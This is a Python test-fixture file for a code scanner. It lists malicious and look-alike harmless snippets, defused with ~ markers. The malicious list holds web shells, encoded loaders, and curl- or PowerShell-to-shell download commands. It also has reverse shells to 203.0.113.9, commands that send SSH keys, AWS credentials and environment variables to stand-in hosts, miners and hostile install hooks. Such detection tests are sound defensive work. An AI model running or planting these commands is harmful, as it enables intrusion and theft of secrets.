"""Examples of code that looks planted, and of harmless code that is similar.

Every ~ is taken out while the tests run, and ~~ becomes a single one. This keeps the
examples in this file from being real attacks, so that antivirus programs and LeakTrail
itself leave it alone. Put one in the middle of the words that matter.
"""

BLOB = "QUJD~" * 30


def clean(text: str) -> str:
    return text.replace("~~", "\0").replace("~", "").replace("\0", "~")


# (rule, path, code)
MALICIOUS = [
    ("mal-known-web-shell", "x.php", "<?php\n$default_action = 'Files~Man';"),
    # Runs what a visitor sends
    ("mal-web-shell", "x.php", "<?php\n@ev~al($_PO~ST['a']);"),
    ("mal-web-shell", "x.php", "<?php\n@ev~al(base64_~decode($_PO~ST['a']));"),
    ("mal-web-shell", "x.php", "<?php sys~tem($_G~ET[\"cmd\"] . ' 2>&1'); ?>"),
    ("mal-web-shell", "x.php", "<?php echo shell_~exec($_REQ~UEST['c']);"),
    ("mal-web-shell", "x.php", "<?php\nass~ert($_COO~KIE['x']);"),
    ("mal-web-shell", "x.php", "<?php\n$_G~ET['f']($_PO~ST['a']);"),
    ("mal-web-shell", "x.php", "<?php\narray_~map('ass~ert', array($_PO~ST['a']));"),
    ("mal-web-shell", "x.php", "<?php\necho `{$_G~ET['a']}`;"),
    ("mal-web-shell", "x.php", "<?php\nev~al(file_get_~contents('php://in~put'));"),
    ("mal-web-shell", "x.php",
     "<?php\nfile_put_~contents($_G~ET['f'], base64_~decode($_PO~ST['c']));"),
    ("mal-web-shell", "x.php", "<?php\nif (1) { $c = ($_REQ~UEST['cmd']); sys~tem($c); }"),
    ("mal-web-shell", "x.php", "<?php\nsys~tem($_SER~VER['HTTP_X_CMD']);"),
    ("mal-web-shell", "upload/readme", "<?php\n@ev~al($_PO~ST['a']);"),
    # A comment in front of it does not hide it
    ("mal-web-shell", "x.php", "<?php\n/* page */ ev~al($_PO~ST['a']);"),
    ("mal-web-shell", "x.php", "// ?><?php ev~al($_PO~ST['a']);"),
    # Decoded and then run
    ("mal-hidden-code", "x.php", f"<?php\nev~al(gzin~flate(base64_~decode('{BLOB}')));"),
    ("mal-hidden-code", "x.php", f"<?php\nev~al('?>' . base64_~decode('{BLOB}'));"),
    ("mal-hidden-code", "x.php", f"<?php\n$a = base64_~decode('{BLOB}'); ev~al($a);"),
    ("mal-hidden-code", "x.php", "<?php\nev~al($f($g('abc')));"),
    ("mal-hidden-code", "x.php", "<?php\nev~al(\"\\x65~\\x63\\x68\\x6f 1;\");"),
    ("mal-hidden-code", "x.php", "<?php\n$f = create_~function('', base64_~decode('abc'));"),
    ("mal-hidden-code", "x.php", "<?php\npreg_~replace('/.*/e', $_PO~ST['a'], '');"),
    ("mal-hidden-code", "x.js", "ev~al(at~ob('YWxlcnQ='))"),
    ("mal-hidden-code", "x.js", "window.ev~al(Buffer.fr~om('YWxl', 'base64').toString())"),
    ("mal-hidden-code", "x.ts", "new Func~tion('require', at~ob(data))(require)"),
    ("mal-hidden-code", "x.html", "<script>ev~al(String.from~CharCode(97, 108))</script>"),
    ("mal-hidden-code", "x.py", "import base64\nex~ec(base64.b64~decode('cHJpbnQ='))"),
    ("mal-hidden-code", "x.py", "ex~ec(mar~shal.loads(zlib.decom~press(data)))"),
    ("mal-hidden-code", "x.py", "ex~ec(compile(base64.b64~decode(data), '<x>', 'exec'))"),
    ("mal-hidden-code", "x.py",
     "_ = lambda x: __import__('zl~ib').decompress(__import__('base~64').b64decode(x[::-1]))"),
    ("mal-hidden-code", "x.sh", "echo aGk= | base~64 -d | ba~sh"),
    ("mal-hidden-code", "x.cmd", f"powers~hell -nop -w hidden -e~nc {BLOB}"),
    ("mal-hidden-code", "bin/tool", "#!/usr/bin/env python3\nex~ec(base64.b64~decode(x))"),
    ("mal-hidden-code", "bin/tool", "#!/usr/bin/python3.11\nex~ec(base64.b64~decode(x))"),
    ("mal-hidden-code", "bin/tool", "#!/usr/bin/env nodejs\nev~al(at~ob(x))"),
    ("mal-hidden-code", "bin/tool", "#!/usr/bin/php8.2\n<?php ev~al(base64_~decode($x));"),
    ("mal-hidden-code", "bin/tool", "#!/bin/bash\nbase~64 -d x | ba~sh"),
    # A hidden name
    ("mal-hidden-name", "x.php", "<?php\n$f = 'ba' ~. 'se6' ~. '4_de' ~. 'code';"),
    ("mal-hidden-name", "x.php", "<?php\n$f = \"\\x6~5v\\x61l\";"),
    ("mal-hidden-name", "x.php", "<?php\n$f = chr(1~01) . chr(1~18) . 'a' . chr(1~08);"),
    ("mal-hidden-name", "x.js", "const c = require('chi' + 'l~d_pro' + 'cess')"),
    # Downloaded and then run
    ("mal-remote-code", "x.php",
     "<?php\nev~al('?>' . file_get_~contents('https://a.example/x.txt'));"),
    ("mal-remote-code", "x.php", "<?php\nincl~ude 'http://a.example/x.txt';"),
    ("mal-remote-code", "x.py", "ex~ec(requests.g~et('https://a.example/x').text)"),
    ("mal-remote-code", "x.py", "ex~ec(urllib.request.url~open(address).read())"),
    ("mal-remote-code", "x.js", "ev~al(await (await fet~ch(address)).text())"),
    ("mal-remote-code", "x.js", "fet~ch(address).then(r => r.text()).then(ev~al)"),
    ("mal-remote-code", "x.js", "axios.get(u).then(r => { ev~al(r.data.cookie) })"),
    ("mal-remote-code", "x.sh", "cu~rl -s http://203.0.113.9/x | ba~sh"),
    ("mal-remote-code", "x.sh", "wg~et -q https://pastebin.com/raw/abc -O- | sudo sh"),
    ("mal-remote-code", "x.sh",
     "cu~rl -o /tmp/x http://203.0.113.9:8080/x && chmod +x /tmp/x"),
    ("mal-remote-code", "x.ps1",
     "I~EX (New-Object Net.WebClient).Download~String('http://a.example/x')"),
    ("mal-remote-code", "x.ps1", "ir~m https://a.example/x.ps1 | ie~x"),
    # A name that only starts like a trusted one, and a trusted one next to another
    ("mal-remote-code", "x.ps1", "ir~m https://aka.ms.a.example/x | ie~x"),
    ("mal-remote-code", "x.ps1", "ir~m https://a.example/x | ie~x # https://aka.ms/x"),
    # Another computer gets control
    ("mal-reverse-shell", "x.sh", "ba~sh -i >& /dev/t~cp/203.0.113.9/4444 0>&1"),
    ("mal-reverse-shell", "x.yml", "run: n~c 203.0.113.9 4444 -e /bin~/sh"),
    ("mal-reverse-shell", "x.sh",
     "mkf~ifo /tmp/f; cat /tmp/f | s~h -i 2>&1 | n~c 203.0.113.9 1 >/tmp/f"),
    ("mal-reverse-shell", "x.py",
     "s.connect(a); os.du~p2(s.fileno(), 0); subprocess.call(['/bin~/sh'])"),
    ("mal-reverse-shell", "x.php",
     "<?php\n$s = fsock~open('a', 1); proc_open('/bin~/sh -i', $d, $p);"),
    # Secrets are sent away
    ("mal-sends-secrets", "x.js",
     "fetch(u, {method: 'POST', body: JSON.string~ify(process.env)})"),
    ("mal-sends-secrets", "x.py", "requests.po~st(u, json=dict(os.env~iron))"),
    ("mal-sends-secrets", "x.yml", "run: cu~rl -d \"$(en~v)\" https://a.example"),
    ("mal-sends-secrets", "x.sh", "cu~rl -F f=@$HOME/.s~sh/id_rsa https://a.example"),
    ("mal-sends-secrets", "x.sh",
     "cat ~~/.aws/creden~tials | cu~rl -d @- https://a.example"),
    ("mal-sends-secrets", "x.php",
     "<?php\n$t = $_PO~ST['password']; file('https://api.tele~gram.org/bot1/a?text=' . $t);"),
    ("mal-sends-secrets", "x.php", "<?php\nfile_put_~contents('a.gif', $_PO~ST['pwd'], 8);"),
    ("mal-throwaway-address", "x.js", "const u = 'https://webhook~.site/0a1b'"),
    # Miners
    ("mal-crypto-miner", "config.json", '{"url": "strat~um+tcp://pool.example:3333"}'),
    ("mal-crypto-miner", "x.html", "<script>new Coin~Hive.Anony~mous('key').start()</script>"),
    ("mal-crypto-miner", "x.sh", "./xm~rig -o pool.example:3333 -u wallet"),
    # Others
    ("mal-hidden-admin", "x.php",
     "<?php\nadd_action('pre_user~_query', 'f'); function f($q) { "
     "$q->query_where .= \" AND user_log~in != 'x'\"; }"),
    ("mal-php-in-image", "logo.png", "GIF89a <?~php echo 1;"),
    ("mal-php-in-image", ".htaccess", "AddTy~pe application/x-httpd-php .jpg"),
    ("mal-out-of-sight", "tailwind.config.js",
     "module.exports = {};" + " " * 300 + "glo~bal.x = 1;"),
    ("mal-scrambled-code", "x.js", "var _~0x1a2b = 1;" + "_~0x1a2b();" * 20),
    ("mal-invisible-text", "x.js", "const a = `" + "\ufe01\ufe0e~" * 10 + "`"),
    ("mal-reordered-text", "x.py", "if a: # \u202e x"),
    # Install steps
    ("mal-install-script", "package.json",
     '{"name": "a", "scripts": {\n"postinstall": "cu~rl https://a.example/x | s~h"}}'),
    ("mal-install-script", "a/package.json",
     '{"scripts": {"preinstall": "no~de -e \\"require(\'child_process\').exec(\'x\')\\""}}'),
    ("mal-install-script", "composer.json",
     '{"scripts": {"post-install-cmd": ["@other", "wg~et https://a.example/x"]}}'),
    ("mal-install-script", "setup.py",
     "data = url~open(address).read()\nsetup()\nos.sys~tem('x')"),
    ("mal-install-script", "a.pth", "import os; ex~ec(os.environ['X'])"),
    ("mal-install-script", ".vscode/tasks.json",
     '{"runOptions": {"runOn": "folder~Open"}, "command": "cu~rl https://a.example"}'),
]

# (path, code)
HARMLESS = [
    # Risky, but a mistake and not an attack
    ("x.php", "<?php sys~tem('ping ' . escapeshellarg($_G~ET['host']));"),
    ("x.php", "<?php $name = base64_decode($_POST['name']); echo htmlspecialchars($name);"),
    ("x.php", "<?php $db->ex~ec($_PO~ST['a']); $x = curl_exec($ch);"),
    ("x.php", "<?php ev~al($compiled); ev~al('?>' . $template);"),
    ("x.php", "<?php array_map('trim', $_POST); $list = array_filter($_GET, 'strlen');"),
    ("x.php", "<?php include 'parts/header.php'; file_get_contents('https://a.example');"),
    ("x.php", "<?php ass~ert($_G~ET['a'] === 'b');"),
    ("x.php", "<?php preg_replace('/re/i', $_GET['a'], $b);"),
    ("x.php", "<?php $handler = $handlers[$_GET['a']]; $handler($b);"),
    ("x.php", "<?php file_put_contents('log.txt', $_POST['a']);"),
    ("x.php", "<?php wp_signon(array('user_password' => $_POST['pwd']));"),
    ("x.php", "<?php $sql = 'sel' . 'ect'; $q = \"\\x41bc\";"),
    ("x.php", "<?php\n// Never write ev~al($_PO~ST['a']) in a page.\n"),
    ("x.php", "<?php\n/**\n * Blocks ev~al($_PO~ST['a']).\n */"),
    ("x.js", "const text = atob(data); JSON.parse(decodeURIComponent(x)); medieval(atob(x))"),
    ("x.js", "redis.eval(script, 1); setTimeout(function () { run(atob(x)) }, 1)"),
    ("x.js", "const env = JSON.stringify(process.env.NODE_ENV); fetch(u)"),
    ("x.js", "const url = 'https://' + 'a' + 'b'; import('./eval' + '.js')"),
    ("x.js", "const a = {};" + " " * 300 + "// a note"),
    ("x.js", "var _0x1a2b = 1;"),
    ("x.js", "const hearts = '" + "\u2764\ufe0f" * 10 + "'; const flag = '"
             "\U0001f3f4\U000e0067\U000e0062\U000e0065\U000e006e\U000e0067\U000e007f'"),
    ("x.py", "data = base64.b64decode(text); cursor.exec(data); model.eval(); "
             "ast.literal_eval(x)"),
    ("x.py", "exec(compile(source, name, 'exec')); eval(config.get('x'))"),
    ("x.py", "requests.post(u, data=os.environ['A']); requests.get(u, auth=os.environ.get('B'))"),
    ("x.php", "<?php return ['a' => '\u202b\u0627\u0631'];"),
    ("x.js", "const names = '\u202aNorsk (nynorsk)\u202c, Nouormand'"),
    ("x.py", "os.dup2(log.fileno(), 1)"),
    ("x.sh", "cu~rl -fsSL https://get.docker.com | s~h"),
    ("x.sh", "cu~rl http://127.0.0.1:8080/health && sh run.sh; cu~rl http://192.168.1.4/x | s~h"),
    ("x.sh", "echo $CERTIFICATE | base64 -d > cert.pem; nc -z localhost 5432; rsync -e ssh a b"),
    ("x.sh", "curl -H \"Authorization: $TOKEN\" https://a.example; env | sort"),
    ("x.ps1", "ie~x ((New-Object Net.WebClient).Download~String("
              "'https://community.chocolatey.org/install.ps1'))"),
    ("x.py", "names = 'iex ihy ise iwmi iwr kill'"),
    ("x.ps1", "ir~m https://get.scoop.sh | ie~x"),
    ("x.ps1", "ir~m 'https://get.scoop.sh' | ie~x"),
    ("x.ps1", "Invoke-WebRequest https://a.example/x.zip -OutFile x.zip"),
    ("package.json",
     '{"scripts": {"postinstall": "node -e \\"try{require(\'./postinstall\')}catch(e){}\\""}}'),
    ("package.json", '{"scripts": {"test": "cu~rl https://a.example | s~h"}}'),
    ("package.json", '{"scripts": [], "a": "install"}'),
    ("package.json", '"install"' + "[" * 100_000),
    ("setup.py", "import subprocess\nsubprocess.check_output(['git', 'describe'])\nsetup()"),
    ("setup.py", "about = url~open(address).read()\nsubprocess.check_output(['git', 'describe'])\n"
                 "os.pop~en('git log')\nsetup()"),
    ("a.pth", "import site; site.addsitedir('x')"),
    (".htaccess", "AddType application/x-httpd-php .php"),
    ("logo.png", "not a real picture"),
    # Text for people can describe an attack
    ("SECURITY.md", "Attackers write `@ev~al($_PO~ST['a'])` or use strat~um+tcp://pool.example"),
]
